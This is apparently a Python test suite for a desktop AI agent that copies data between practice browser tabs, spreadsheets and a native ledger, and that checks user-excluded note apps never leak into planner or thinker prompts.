"""Work that spans windows: reading one while acting in another, whole columns from table to table, two tabs side by side. Practice windows only.

    python lab/aside.py lab/across_test.py                    without a model: what is read, what is written, what is refused
    python lab/aside.py lab/across_test.py notes              only synthetic windows, no browser or model
    python lab/across_test.py cell                           direct cell write with a simulated tab switch
    python lab/across_test.py note-planner                   only the planner with synthetic windows
    python lab/across_test.py note-history                   only two-request note history
    python lab/across_test.py note-thinker                   only the offline hard-question and search handoffs
    python lab/aside.py lab/across_test.py claude [names]     goals in plain words, scored from what the pages themselves hold
    python lab/aside.py lab/across_test.py before [names]     the same goals without across.py
"""
from here import LAB, ROOT, SCRATCH
import json, os, sys, threading, time
from pathlib import Path
from types import SimpleNamespace as Fake
sys.path[:0] = [ROOT, LAB]; sys.stdout.reconfigure(encoding="utf-8")
import lab_chrome as lc, native, page, pc, undo
from hands import Hands; from desk import Desk; from desktop import Desktop; from pilot import TerpPilot, SYSTEM, DESK
HERE = (Path(__file__).parent / "across.html").as_uri(); good, u = [], native.u


def check(name, ok, seen=""):
    good.append(bool(ok)); print("PASS" if ok else "FAIL", name, "" if ok else f"| {seen!r}"[:700], flush=True)


def refuses(says, f):
    try: f()
    except (pc.Trouble, undo.Gone, page.Moved) as e: return any(x in str(e) for x in says.split("|")) or print("   it said:", e)
    print("   it did not refuse")


class Script:
    """A brain that writes what the test tells it to, and keeps what it was asked."""
    short, slow, cut = True, False, 0
    def __init__(self): self.asked, self.next = [], []
    def ask(self, prompt, on_text=None, picture=None):
        self.asked.append(prompt); step = self.next.pop(0); on_text((step(prompt) if callable(step) else step) + "\n")
    def drop(self): return True


class Room:
    """The practice windows: orders, a sheet, a mail and a shop with two tabs in one Chrome, and a native ledger."""
    def __init__(self, plain=False):
        self.h = Hands("across"); self.h.call("set_agent_cursor_enabled", enabled=False); self.w = {}
        self.p, self.w["orders"] = lc.start(self.h, HERE + "#orders")
        self.d = d = Desktop(self.h, only={self.p.pid}); d.watching = False; self.brought = []
        for name in ("cells", "inputs", "mail", "lens"): self.w[name] = self.window(HERE + "#" + name)
        self.js("lens", f"window.open({HERE + '#lens2'!r}, '_blank'); 1", gesture=True); self.js("orders", f"window.open({HERE + '#cells2'!r}, '_blank'); 1", gesture=True); time.sleep(.6)
        self.desk = Desk("ledger", "ledger.ps1"); d.only.add(self.desk.pid); time.sleep(.5)
        self.w["ledger"] = next(x["window_id"] for x in d.windows() if x["pid"] == self.desk.pid)
        self.first("lens"); self.first("orders")
        front = d.front_of; d.front_of = lambda x: (self.brought.append(x["title"]), setattr(d, "front", x["window_id"]), d.at(x))[2]
        self.brain, self.asked = Script(), []
        self.L = TerpPilot(self.h, self.brain, lambda what, chosen="": (self.asked.append(what), self.yes)[1], lambda k, **f: k in ("repair", "note") and print("      ", k, str(f)[:300]))
        self.L.services, self.yes = dict(pc=lambda s, w: None), False
        if not plain:
            from across import Across
            self.host = Fake(terppilot=self.L, desktop=d, hands=self.h, approve=lambda what, chosen: self.L.approve(what, chosen), quick=lambda t, w: None, system=Fake(selected=lambda w: "")); self.host.across = a = Across(self.host)
            self.host.owner = lambda do: a if do in a.DO else None; self.L.host, self.a = self.host, a

    def window(self, url):
        before = {x["window_id"] for x in self.d.windows()}
        lc.window(url)
        end = time.time() + 12
        while time.time() < end:
            new = [x["window_id"] for x in self.d.windows() if x["window_id"] not in before]
            if new: time.sleep(.6); return new[0]
            time.sleep(.1)
        raise RuntimeError("no window for " + url)
    def first(self, name):
        """The first tab of that window is the one that shows."""
        tabs = page.tabs(self.w[name])
        if not tabs[0]["selected"]: self.d.at(self.entry(name)).click(tabs[0]); time.sleep(.5)
    def entry(self, name): return next(x for x in self.d.windows() if x["window_id"] == self.w[name])
    def at(self, name): self.d.front = self.w[name]; return self.d.current()
    def n(self, name): self.d.windows(); return self.d.numbers[self.w[name]]
    def js(self, name, code, gesture=False):
        t = lc.Tab(next(x for x in lc.pages() if x["url"].endswith("#" + name))["webSocketDebuggerUrl"])
        try: return t.call("Runtime.evaluate", expression=code, returnByValue=True, userGesture=gesture)["result"]["result"].get("value")
        finally: t.close()
    def rows(self, name): return [r for r in (self.js(name, "S.rows") if name != "ledger" else self.desk.state()["rows"])]
    def fresh(self, *names):
        for n in names: self.js(n, "location.reload(); 1")
        time.sleep(1.2)
    def say(self, goal, where, *answers, talk=()):
        self.brain.next, self.brain.asked = list(answers), []; self.asked.clear()
        return self.L.run(goal, self.at(where), 8, self.d, talk)
    def numbers(self):
        """Three order numbers without their amounts, the last one unknown to the shop."""
        self.js("inputs", f"[3, 4, 5].forEach((r, i) => {{const b = document.querySelector(`input[data-r='${{r}}'][data-c='0']`); b.value = ['{ORDERS[20]}', '{ORDERS[3]}', 'TP-1'][i]; b.dispatchEvent(new Event('input', {{bubbles: true}}))}})")
    def close(self): self.d.watching = False; self.desk.close(); lc.stop(); self.h.close()


ORDERS = [f"TP-{40817 + i * 37}" for i in range(24)]; TOTALS = [f"${19.5 + i * 7.35:.2f}" for i in range(24)]


def note_sources():
    from across import Across, NOTE_QUESTION, defer_notes
    def row(n, app, title):
        return dict(window_id=n, pid=n + 100, app_name=app + ".exe", title=title, minimized=False)
    front = row(1, "Slack", "Slack")
    wrong = row(2, "Notepad", "Obsidian Notes - Notepad")
    vault = row(3, "Obsidian", "Plan - Work")
    second = row(4, "Obsidian", "Another vault")
    spoof = row(5, "Editor", "Answer - Notes - Obsidian")
    sheet = row(6, "Excel", "Budget.xlsx")
    one = row(7, "OneNote", "Projects")
    reads, visits, private, changed = [], [], set(), {}
    def at(x):
        n = x["window_id"]
        def look():
            reads.append(n)
            return Fake(at=x, app=changed.get(n, x["app_name"]), describe=lambda: f"<body {n}>")
        return Fake(at=x, app=x["app_name"], look=look)
    d = Fake(seen=[wrong["title"]], windows=lambda age=2: visits.append(age) or rows, numbers={i:i for i in range(1, 8)}, at=at, shy=private.__contains__)
    a = Across(Fake(desktop=d, terppilot=Fake(written=lambda step: "window 2")))
    a.more = lambda *args, **kw: ""
    def expect(text, want, first=front, ask=False, discard=False):
        reads.clear()
        source = {"question": NOTE_QUESTION}
        question = a.note_question(text, at(first), source=source)
        ready = source["question"] == question
        source["question"] = NOTE_QUESTION
        prompt, near = a.beside(text, at(first), source=source)
        included = [] if discard else want
        check(text, ready and source["question"] == (NOTE_QUESTION if ask or discard else "")
              and reads == want and bool(question) == ask and not any(x["title"] in question for x in rows)
              and set(near) == ({first["window_id"], *included} if included else set())
              and {i for i in d.numbers if f"<body {i}>" in prompt} == set(included)
              and bool(prompt) == bool(included), (reads, list(near), question))

    rows = [front, wrong]
    check("ordinary requests do not even list windows at the question gate",
          all(not a.note_question(t, at(front)) for t in ("Open Obsidian", "How do I take notes in Obsidian?", "Write a note", "Write a note about obsidian", "Use my notes")) and not visits)
    prefix, final = "Use my notes", "Use my notes from Obsidian"
    check("an unfinished note source never lists or reads even the only other window",
          all(defer_notes(t) and a.beside(t, at(front), still=True) == ("", {}) for t in (prefix, final))
          and not visits and not reads and not defer_notes("Compare these two tabs"))
    expect(final, [], ask=True)
    expect(prefix, [2])
    rows.extend([spoof, vault])
    use = "Use my Obsidian notes to answer this"
    visits.clear()
    expect(use, [3])
    check("the source is checked against fresh driver records", visits == [0, 0, 0], visits)
    expect("Use my notes from Obsidian to answer this", [3])
    expect("Use my Obsidian notes and answer this", [3])
    expect("Read my Obsidian notes", [3])
    expect("Write a note about obsidian", [])
    expect("Use my notes", [2])
    expect(use, [], first=vault)
    rows.remove(vault)
    expect(use, [], ask=True)
    expect("Use my notes from Obsidian to answer this", [], ask=True)
    rows.extend([vault, second])
    expect(use, [], ask=True)
    expect(use, [], first=vault)
    rows.remove(second)
    private.add(3)
    expect(use, [], ask=True)
    private.clear()
    changed[3] = "Notepad.exe"
    expect(use, [3], discard=True)
    changed.clear()
    reads.clear()
    for reason, replacement in (("gone", []), ("another vault", [second]), ("same handle, new owner", [dict(vault, pid=999)])):
        source = {}
        a.note_question(use, at(front), source=source)
        rows[-1:] = replacement
        check("before reading: " + reason,
              source == {"windows": (("obsidian.exe", 3, 103),), "question": ""}
              and a.beside(use, at(front), source=source) == ("", {}) and source["question"] == NOTE_QUESTION and not reads)
        rows = [front, wrong, spoof, vault]
    rows.append(second)
    source = {}
    a.note_question(use, at(vault), source=source)
    check("a different window of the same app came to the front",
          a.beside(use, at(second), source=source) == ("", {}) and source["question"] == NOTE_QUESTION and not reads)
    rows.remove(second)
    private.add(3)
    check("the current source became private between the two checks",
          a.beside(use, at(vault), source=source) == ("", {}) and source["question"] == NOTE_QUESTION and not reads)
    private.clear()
    rows.extend([sheet, one])
    expect("Compare my Obsidian notes with the spreadsheet", [3, 6])
    expect("Compare my notes in Obsidian with OneNote", [3, 7])
    visits.clear()
    for text in ("Answer this without using my Obsidian notes", "Do not use my Obsidian notes to answer this",
                 "Don't read my notes from Obsidian", "Answer this without my notes", "Ignore my notes and answer this",
                 "Do not use my notes to answer this", "Answer this without using Notepad", "Do not use my Obsidian or OneNote notes",
                 "Use my notes, but not my Obsidian notes", "Use my OneNote notes, not my OneNote notes",
                 "Use my Notepad++ notes, not my Notepad plus plus notes", "Do not use my private work notes",
                 "Answer this without referring to my meeting notes", "Do not read from my Obsidian notes",
                 "I don't want you to use my Obsidian notes", "Do not pull any data from my notes",
                 "I do not want you to read anything in OneNote", "Use no notes to answer this",
                 "Answer without reading the content of my notes"):
        expect(text, [])
    expect("Don't look at or use my Obsidian notes", [])
    expect("Do not read or quote my Obsidian notes", [])
    expect("Answer this without opening or searching my Obsidian notes", [])
    check("excluded notes do not even list other windows", not visits, visits)
    expect("Read or quote my Obsidian notes", [3])
    expect("Use my OneNote notes, but don't send or post the draft", [7])
    expect("Use my OneNote notes, not my Obsidian notes", [7])
    expect("Use my OneNote notes to answer this, but do not use my Obsidian notes", [7])
    expect("Do not use my Obsidian notes, use my OneNote notes", [7])
    expect("Use my notes, do not send it", [2])
    expect("Ignore my email and use my Obsidian notes", [3])
    expect("Don't send it. Use my Obsidian notes to answer this", [3])
    expect("Use my Notepad notes to answer this", [2])
    extra = []
    a.more = lambda window, *args, **kw: extra.append(window.at["window_id"]) or ""
    expect("Use my OneNote notes, not my Obsidian notes", [7], first=vault)
    check("the excluded foreground app contributes no extra text", extra == [7], extra)
    private.add(3)
    expect("Use my OneNote notes, not my Obsidian notes", [7])
    private.clear()
    private.add(7)
    expect("Use my OneNote notes, not my Obsidian notes", [], ask=True)
    expect("Compare my notes in Obsidian with OneNote", [], ask=True)


def note_planner(history_only=False):
    """Exercise the first prompt and every later one, including direct steps from a mistaken planner."""
    import injection_test as rig
    from across import Across
    from horizon_script import Script as Planner
    goal = "Use my OneNote notes, not my Obsidian notes"
    secret, allowed, ordinary = "VAULT_BODY_3259", "ALLOWED_BODY_8126", "EDITOR_BODY_2754"

    def case(name, first, step=None, replace=False, request=goal, expected=(), history=None, handoff=None, correction=None):
        reads, peeked = [], []

        class Window(rig.Native):
            def read(self):
                reads.append(self.words)
                return self
            look = steady = filled = glance = settle = read

        def make(n, app, body):
            row = dict(window_id=100 + n, pid=200 + n, app_name=app + ".exe", title=app, minimized=False)
            return Window(dict(role="Text", label=body), text=body, title=app, url="", app=row["app_name"], at=row)

        windows = {1: make(1, "Editor", ordinary), 2: make(2, "OneNote", allowed), 3: make(3, "Obsidian", secret)}
        if not history and not handoff and not correction and request != "What is this?":
            windows[3].at["title"] = "Obsidian " + secret
        front = windows[first]
        by_id = {w.at["window_id"]: w for w in windows.values()}
        d = Fake(current=lambda: front, known=by_id.get, at=lambda row: by_id[row["window_id"]],
                 view=lambda n, show=False: windows[n], numbers={w.at["window_id"]: n for n, w in windows.items()},
                 windows=lambda age=2: [w.at for w in windows.values()], seen=[], shy=lambda hwnd: False,
                 describe=lambda w: "Open windows: 1 Editor, 2 OneNote, 3 " + windows[3].at["title"])

        prior, follow = "Use my Obsidian notes to answer this", []
        quoting = bool(history)

        def plan(prompt):
            if quoting:
                return [dict(do="answer", say="The vault says " + secret if secret in prompt else "No note.")]
            if handoff:
                if allowed in prompt and not follow:
                    follow.append(prompt)
                    return [dict(do="peek", window=2), dict(do="look")]
                return [dict(do="think", needs="nothing")]
            if history:
                follow.append((prompt, tuple(p.brain.prompts[:-1])))
            if correction and peeked:
                follow.append((p.brain, prompt))
                if correction == "retry" and len(follow) == 1:
                    raise RuntimeError("planner unavailable after the correction")
                return [dict(do="ask", say="What else?")]
            if step and len(brain.prompts) == 1:
                if replace:
                    # A near window number still exists but now belongs to a different process.
                    old = windows[2]
                    old.app, old.title, old.words = "Obsidian.exe", "Obsidian", secret
                    old.at.update(app_name=old.app, title=old.title, pid=909)
                    old.rows[1]["label"] = secret
                return [step, dict(do="look")] if step["do"] == "peek" or replace else [step]
            return [dict(do="ask", say="What else?")]

        brain = Planner(plan)
        p = TerpPilot(rig.Driver(front), brain, lambda *a, **kw: False)
        h = p.host = Fake(desktop=d, terppilot=p, quick=lambda *a: None, system=Fake(selected=lambda w: ""))
        h.across = Across(h)
        h.across.more = lambda *args, **kw: ""
        h.owner = lambda do: h.across if do in h.across.DO else None
        if history or handoff or correction:
            def renew():
                p.brain.close()
                p.brain, p.sent = Planner(plan), 0
                return True
            p.renew = renew
        if correction in ("briefing", "ordinary briefing"):
            from pilot import LARGE
            # Desktop.describe normally appends Session.around, including local notes.
            # Keep the same large Editor visible so a delta can quote lines that disappeared.
            briefing = "OLD_BRIEFING_6753"
            front.words += " Draft paragraph." * (LARGE // 16 + 1)
            d.describe = lambda w: "Open windows:\n" + "\n".join(
                json.dumps(dict(window=n, app=v.app, title=v.title)) for n, v in windows.items()
            ) + "\nWhat you know about the user:\n- " + briefing
            def after_second_call():
                if peeked:
                    return None
                if len(brain.prompts) < 2:
                    return ""
                peeked.append(len(brain.prompts) == 2 and briefing in brain.prompts[0] and secret in brain.prompts[1]
                              and secret in reads and any(secret in report for report in p.came))
                reads.clear()
                return request
            got = p.run("Use my notes to answer this", front, 4, d, late=after_second_call)
            excluded = correction == "briefing"
            text = "\n".join(prompt for _, prompt in follow)
            carried = any(secret in report for report in p.came + p.told)
            check(name, peeked == [True] and p.goal == request and got["status"] == "ask" and got["say"] == "What else?"
                  and len(follow) == 1 and request in text and carried == (not excluded)
                  and (follow[0][0] is not brain and ordinary in text and briefing not in text and secret not in text
                       and secret not in reads if excluded else follow[0][0] is brain),
                  dict(peeked=peeked, calls=len(follow), editor=ordinary in text, briefing=briefing in text,
                       vault=secret in text, carried=carried, status=got["status"]))
            return
        if correction:
            from across import note_apps, omitted_notes
            def late():
                if peeked:
                    return None
                if not any(secret in report for report in getattr(p, "told", ())):
                    return ""
                # Only change the request once the real peek has already returned its report.
                peeked.append(secret in reads)
                reads.clear()
                return request
            spare = Planner(plan)
            p.mend = lambda error: spare
            got = p.run("Use my notes to answer this", front, 4, d, late=late)
            excluded = correction != "ordinary"
            seen = [secret in text for _, text in follow]
            carried = any(secret in report for report in p.came + p.told)
            check(name, peeked == [True] and p.goal == request and got["status"] == "ask" and got["say"] == "What else?"
                  and not note_apps(request) and omitted_notes(request) == ({"obsidian.exe"} if excluded else set())
                  and seen == [not excluded] * (2 if correction == "retry" else 1) and carried == (not excluded)
                  and all(request in text and (not excluded or planner is not brain) for planner, text in follow)
                  and (correction != "retry" or follow[-1][0] is spare)
                  and (not excluded or secret not in reads),
                  dict(peeked=peeked, seen=seen, carried=carried, reads=reads, retry=len(spare.prompts), status=got["status"]))
            return
        if handoff:
            import app
            from unittest.mock import patch
            if handoff == "corrected":
                corrections = iter(["", request, None])
                got = p.run(prior, front, 4, d, late=lambda: next(corrections, None))
            else:
                got = p.run(request, front, 4, d)
            ready = got["status"] == "think" and p.goal == request and follow and allowed in reads
            if not ready:
                check(name, False, (got, p.goal, reads))
                return
            if handoff == "switched":
                # Keep the cached OneNote object intact. The desktop now reports a new owner of that handle.
                windows[2] = make(2, "Obsidian", secret)
                windows[2].at["pid"] = 909
                by_id[windows[2].at["window_id"]] = windows[2]
            sent = []
            reads.clear()
            s = app.Session.__new__(app.Session)
            s.host, s.desktop, s.terppilot, s.notes = h, d, p, Fake(fit=lambda *args: [])
            s.thinker, s.searcher, s.waking, s.pictures, s.alone = None, None, None, 0, False
            s.push, s.speak, s.draws = lambda **kw: None, lambda cue: None, lambda text: False
            s.new_thinker = lambda: Fake(gone=lambda: False, ask=lambda text, *a, **kw: sent.append(text) or dict(final="Answer."))
            with patch.object(app.gaming, "playing", return_value=False), patch.object(app.gaming, "closed", return_value=None), \
                    patch.object(app.tongue, "note", return_value=""):
                try:
                    s.think(p.goal, [], got["needs"])
                except app.NoPicture:
                    if handoff != "switched":
                        raise
            text = "\n".join(sent)
            check(name, secret not in reads and secret not in text and
                  (allowed not in text if handoff == "switched" else len(sent) == 1 and request in text and allowed in text),
                  dict(reads=reads, allowed=allowed in text, excluded=secret in text, calls=len(sent)))
            return
        if history:
            first_result = p.run(prior, front, 4, d, talk=["user: " + prior])
            quoted = first_result["say"]
            check(name + ": the first answer quotes the actual note",
                  first_result["status"] == "answer" and secret in quoted and secret in reads, first_result)
            reads.clear()
            quoting = False
            talk = ["user: " + prior, "assistant: " + quoted, "user: " + request] if history != "planner" else []
            if history == "talk":
                renew()  # Isolate the history supplied by the caller from a planner's own conversation.
            if history == "stale":
                p.renew = lambda: True  # a planner supplier must actually replace the old one
            got = p.run(request, front, 4, d, talk=talk)
            if history == "stale":
                check(name, not follow and got["status"] == "ask" and "separate conversation" in got["say"], got)
                return
            recent = any(secret in text for text, _ in follow)
            retained = any(secret in old for _, prompts in follow for old in prompts)
            safe = recent and retained if history == "ordinary" else not recent and not retained
            check(name, safe and secret not in reads and got["status"] == "ask" and follow
                  and allowed in follow[0][0] and got["say"] == "What else?",
                  dict(recent=recent, retained=retained, reads=reads, status=got["status"], calls=len(follow)))
            return
        got = p.run(request, front, 4, d)
        leaks = [i for i, prompt in enumerate(brain.prompts, 1) if secret in prompt]
        check(name, got["status"] == "ask" and got["say"] and not leaks and secret not in reads
              and all(marker in brain.prompts[0] for marker in expected if brain.prompts)
              and (not expected or brain.prompts and got["say"] == "What else?"),
              (got["status"], got["say"], reads, "prompts with excluded text", leaks))

    case("exclusion with recent talk and the same planner", 1, history="both")
    case("exclusion with recent talk and a fresh planner", 1, history="talk")
    case("exclusion with the same planner and no recent talk", 1, history="planner")
    case("failed isolation sends no request to the old planner", 1, history="stale")
    case("ordinary follow-up keeps the conversation", 1, request="Use my OneNote notes to answer this", history="ordinary")
    if history_only:
        return
    corrected = "Use my notes to answer this, but not my Obsidian notes"
    case("exclusion after peek drops the pending report", 1, dict(do="peek", window=3), request=corrected, correction="immediate")
    case("retry after a late exclusion cannot recover the peek", 1, dict(do="peek", window=3), request=corrected, correction="retry")
    case("a longer request without an exclusion keeps the peek", 1, dict(do="peek", window=3),
         request="Use my notes to answer this in one sentence", correction="ordinary")
    case("a late exclusion cannot quote removed briefing lines in a window delta", 1, dict(do="peek", window=3),
         request=corrected, correction="briefing")
    case("an ordinary continuation after two calls keeps the editor and peek context", 1, dict(do="peek", window=3),
         request="Use my notes to answer this in one sentence", correction="ordinary briefing")
    case("ordinary OneNote peek reaches the thinker", 1, request="Use my OneNote notes to answer this", handoff="ordinary")
    case("excluding Obsidian preserves a OneNote peek", 1, handoff="excluded")
    case("a corrected source carries only the allowed note to the thinker", 1, handoff="corrected")
    case("a replaced OneNote source cannot supply the thinker", 1, handoff="switched")
    case("excluded foreground before the first prompt", 3)
    case("excluded later window", 1, dict(do="window", window=3))
    case("excluded peek", 1, dict(do="peek", window=3))
    case("exclude the source even when opening the app directly", 1, dict(do="open", app="Obsidian"))
    case("an unnamed note exclusion includes the active vault", 3, request="Summarize this without using my notes")
    case("a malformed window step cannot bypass the exclusion", 1, dict(do="peek", window=[3]))
    case("a near window changed owners", 1, dict(do="window", window=2), replace=True)
    case("the named source and unrelated foreground are still available", 1, expected=(ordinary, allowed))
    draft = "Use my OneNote notes to list the deadlines, then draft a reply"
    for ending in (". Do not use my Obsidian notes.", ". Don't look at or use my Obsidian notes.",
                   ". Do not read or quote my Obsidian notes.", " without opening or searching my Obsidian notes."):
        case("multi-step request: " + ending.lstrip(". "), 1, request=draft + ending, expected=(ordinary, allowed))
    case("the allowed note in front", 2, expected=(allowed,))
    case("an unrelated request in the editor", 1, request="What is this?", expected=(ordinary,))


def note_thinker():
    """Capture what actually leaves the thinker, not just the prompt passed to its ask method."""
    from unittest.mock import patch
    import app, brain

    prior = "Read my Obsidian notes"
    excluded = "Use my OneNote notes, not my Obsidian notes"
    ordinary = "What did you just read?"
    secret = "VAULT_BODY_9235"

    def case(name, history, needs="nothing", question=excluded):
        sent = []

        def create(*, messages, **kw):
            # OpenBrain appends its answer to this same list as soon as the stream ends.
            sent.append(tuple(m["content"] for m in messages))
            answer = "The note says " + secret if s.terppilot.goal == prior and secret in sent[-1][-1] else "Answer."
            return iter([Fake(choices=[Fake(delta=Fake(content=answer), finish_reason="stop")])])

        def thinker(setup=None):
            client = Fake(chat=Fake(completions=Fake(create=create)), close=lambda: None)
            return brain.OpenBrain("fixture", "Answer briefly.", "https://example.invalid/v1", client=client)

        def searcher(setup):
            # Web search has a separate conversation and requires a search receipt.
            messages = []
            def ask(text, heard, picture):
                messages.append(text)
                sent.append(tuple(messages))
                return dict(final="Answer.", search="hits")
            return Fake(runs=setup["brain"], ask=ask, gone=lambda: False, close=lambda: None, kill=lambda: None)

        def unexpected(role, error, model):
            raise error

        def window(app_name, text, n):
            return Fake(at=dict(window_id=n, pid=100 + n), app=app_name, title=app_name, describe=lambda: text)

        s = app.Session.__new__(app.Session)
        s.host, s.notes = Fake(), Fake(fit=lambda *args: [])
        s.thinker, s.searcher, s.waking, s.pictures, s.alone = None, None, None, 0, False
        s.terppilot = Fake(goal=prior, halted=False, gone=lambda: False, window=window("Obsidian.exe", secret, 3), came=[])
        s.new_thinker, s.search_brain = thinker, searcher
        s.search_setup = lambda: dict(brain=dict(use="claude"))
        s.spare = Fake(gave_up=unexpected)
        s.push, s.speak, s.draws = lambda **kw: None, lambda cue: None, lambda text: False
        quoted = s.think(prior, [("user", prior)], "window")
        assert secret in quoted and len(sent) == 1 and secret in sent[0][-1]
        conversation = [("user", prior), ("assistant", quoted)]
        if history == "talk":
            s.thinker.close()
            s.thinker = None
        if history == "search":
            sent.clear()
            first = "Find more about that on the web"
            s.think(first, conversation, "web")
            check("the first web request leaves local note history behind",
                  len(sent) == 1 and first in sent[0][-1] and all(secret not in m and prior not in m for m in sent[0]))
            # Seed only the fake searcher's own history. Its next ordinary
            # request must retain the marker before the exclusion drops it.
            s.searcher.ask(secret, None, None)
            follow = "What else did you find?"
            s.think(follow, [], "web")
            check("an ordinary web request still uses the seeded search conversation",
                  follow in sent[-1][-1] and secret not in sent[-1][-1] and secret in sent[-1][:-1])
        s.terppilot.goal, s.terppilot.window = question, window("OneNote.exe", "ALLOWED_BODY", 2)
        talk = conversation + [("user", question)] if history in ("talk", "both") else []
        sent.clear()
        if history == "blocked":
            s.terppilot.window = window("Obsidian.exe", secret, 3)
            try:
                s.think(question, talk, needs)
            except app.NoPicture:
                check(name, not sent)
            else:
                check(name, False)
            return
        if history == "context":
            s.terppilot.came = [secret]
            s.notes.fit = lambda *args: [secret]
        answer = s.think(question, talk, needs)
        if history == "context":
            check("an allowed window still reaches the isolated thinker", "ALLOWED_BODY" in sent[0][-1])
        current = any(secret in request[-1] for request in sent)
        retained = any(secret in message for request in sent for message in request[:-1])
        expected = (True, True) if question == ordinary else (False, False)
        check(name, len(sent) == 1 and question in sent[0][-1] and answer == "Answer." and (current, retained) == expected,
              dict(current=current, retained=retained, requests=len(sent)))

    with patch.object(app.gaming, "closed", return_value=None), patch.object(app.gaming, "playing", return_value=False), \
            patch.object(app.tongue, "note", return_value=""):
        case("think nothing excludes the prior quote from recent talk", "talk")
        case("think nothing does not resend the old window with empty talk", "thinker")
        case("an ordinary hard question keeps both sources of context", "both", question=ordinary)
        case("web handoff excludes the prior quote from recent talk", "talk", "web")
        case("web handoff does not reuse a search that saw the excluded quote", "search", "web")
        case("the thinker revalidates the window before reading it", "blocked", "window")
        case("a current allowed window cannot import unscoped memories", "context", "window")


def cell_guard():
    from across import Across
    checked, wrote = [], []
    def left_tab():
        checked.append(True)
        raise pc.Trouble("you went to another tab")
    direct = dict(box=True, el=Fake(GetCurrentPattern=lambda *_: Fake(QueryInterface=lambda *_: Fake(SetValue=wrote.append))))
    a = Across.__new__(Across)
    def put(stay):
        a.write(Fake(sheet=True), Fake(tap=True), direct, "x", 0, True, False, stay)
    check("a cell that takes text without a click checks the tab first",
          refuses("you went to another tab", lambda: put(left_tab)) and checked == [True] and not wrote, (checked, wrote))
    wrote.clear()
    put(lambda: None)
    check("a cell on the same tab takes its value once", wrote == ["x"], wrote)
    # The page can wake slowly. A refusal after the click is too late if a
    # button in a different tab has already received the press.
    from unittest.mock import patch
    for when in ("wake", "move"):
        events = []
        browser = Fake(at={"window_id": 10}, point=lambda _: (2, 3), fox=False,
                       stir=lambda: events.append("wake"), strays=lambda *a: False)
        browser.tap = page.Page.tap.__get__(browser)
        def guard(*a):
            if when in events:
                raise pc.Trouble("you went to another tab")
        with patch.object(page, "fox", return_value=False), patch.object(page, "u") as user:
            user.AttachThreadInput.return_value = False
            user.GetWindowThreadProcessId.return_value = 1
            user.PostMessageW.side_effect = lambda h, msg, *rest: events.append("move" if msg == 0x200 else msg)
            stopped = refuses("you went to another tab", lambda: a.write(
                Fake(sheet=True), browser, dict(box=False, el=None), "x", 0, False, False, guard))
        check(f"a tab change during {when} prevents button down",
              stopped and when in events and 0x201 not in events and 0x202 not in events, events)
    cells = {(0, 0): "TP", (1, 0): "done", (2, 0): "TP-123"}
    table = Fake(text=lambda r, c: cells[r, c], same=lambda v, s: v == s)
    a.reach = lambda *_: None
    a.put = lambda to, window, want: cells.update(want)
    a.back = [(table, None, {(0, 0): undo.Begun("TP-123"), (1, 0): "done", (2, 0): undo.Begun("TP-123")})]
    warning = a.empty()
    check("undo leaves an uncertain prefix alone and clears confirmed values",
          cells == {(0, 0): "TP", (1, 0): "", (2, 0): ""} and bool(warning), (cells, warning))


def without_model(R):
    cell_guard()
    note_sources()
    a, clip, front = R.a, u.GetClipboardSequenceNumber(), u.GetForegroundWindow()
    name = lambda prompt, where: next(l.split()[1] for l in prompt.split("\n") if l.startswith("Table") and f"in {where}:" in l)
    J = lambda **k: json.dumps({k_.rstrip("_"): v for k_, v in k.items()})
    only = lambda *names: setattr(R.d, "windows", lambda: [x for x in real() if x["window_id"] in [R.w[n] for n in names]]); real = R.d.windows
    COPY = "Copy the order numbers and totals from this page into the spreadsheet"
    # one answer: read here, written there
    for sheet in ("cells", "inputs"):
        only("orders", sheet); n = R.n(sheet); fill = lambda p, **more: J(do="fill", from_=name(p, "this window"), to=name(p, f"window {n}"), cols={"Order": "Order number", "Total": "Amount"}, **more)
        r = R.say(COPY, "orders", lambda p: f'window {n}\n{fill(p)}\ndone "Copied them over."'); rows, prompt = R.rows(sheet), R.brain.asked[0]
        check(f"{sheet}: 24 orders with totals go below what was there, in one answer ({r['total_ms']} ms)", r["status"] == "done" and r["calls"] == 1 and rows[0] == ["TP-40100", "$5.00", "yes"] and
              [x for x in rows[1:25]] == [[o, t, ""] for o, t in zip(ORDERS, TOTALS)] and not any(map(any, rows[25:])), (r["say"], rows[:4]))
        check(f"{sheet}: the brain saw the last order, which is scrolled out of sight", ORDERS[-1] in prompt and "Text further down" not in prompt)
        r = R.say("undo that", sheet); check(f"{sheet}: undo empties just those cells again ({r['total_ms']} ms)", r["status"] == "done" and R.rows(sheet)[:2] == [["TP-40100", "$5.00", "yes"], ["", "", ""]] and not any(map(any, R.rows(sheet)[1:])), (r["say"], R.rows(sheet)[:3]))
        r = R.say(COPY, "orders", lambda p: f'window {n}\n{fill(p, only=[2, 6], row=5)}\ndone "Two of them."'); rows = R.rows(sheet)
        check(f"{sheet}: only some rows, beginning at a certain one", [x[0] for x in rows if x[0]] == ["TP-40100", ORDERS[1], ORDERS[5]] and rows[4 - (sheet == "cells")][:2] == [ORDERS[1], TOTALS[1]], rows[:8])
        a.more(R.at(sheet).read()); t, mine = list(a.tables.values())[-1], R.at(sheet).read(); a.more(R.at("orders").read()); src = list(a.tables)[-1]; go = lambda **k: a.fill(dict(dict(from_=0, to=t.name, **{"from": src}), **k), mine)
        before = R.rows(sheet)
        check(f"{sheet}: a row that is taken is not written over", refuses("already has", lambda: go(cols={"Order": "Order number"}, row=2 if sheet == "cells" else 1)) and R.rows(sheet) == before)
        check(f"{sheet}: a column that is not there is not guessed", refuses("no one column", lambda: go(cols={"Order": "Shipping"})) and refuses("no one column", lambda: go(cols={"Weight": "Amount"})) and R.rows(sheet) == before)
        check(f"{sheet}: too little room is said before anything is written", refuses("not enough room", lambda: go(cols={"Order": "Order number"}, row=20)) and R.rows(sheet) == before)
        R.fresh(sheet)
    # values that belong to a number that is there already
    R.numbers()
    only("orders", "inputs"); n = R.n("inputs")
    r = R.say("Look up the totals of these orders on this page and add them in the spreadsheet", "orders", lambda p: f'window {n}\n' + J(do="fill", from_=name(p, "this window"), to=name(p, f"window {n}"), cols=dict(Total="Amount"), by={"Order": "Order number"}) + '\ndone "Added them."')
    rows = R.rows("inputs"); check("each total goes next to its own order number, and the unknown one stays empty", rows[3:6] == [[ORDERS[20], TOTALS[20], ""], [ORDERS[3], TOTALS[3], ""], ["TP-1", "", ""]] and not any(map(any, rows[6:])), rows[:7])
    # a native table: written to, and read for a mail
    only("ledger", "orders"); n = R.n("ledger")
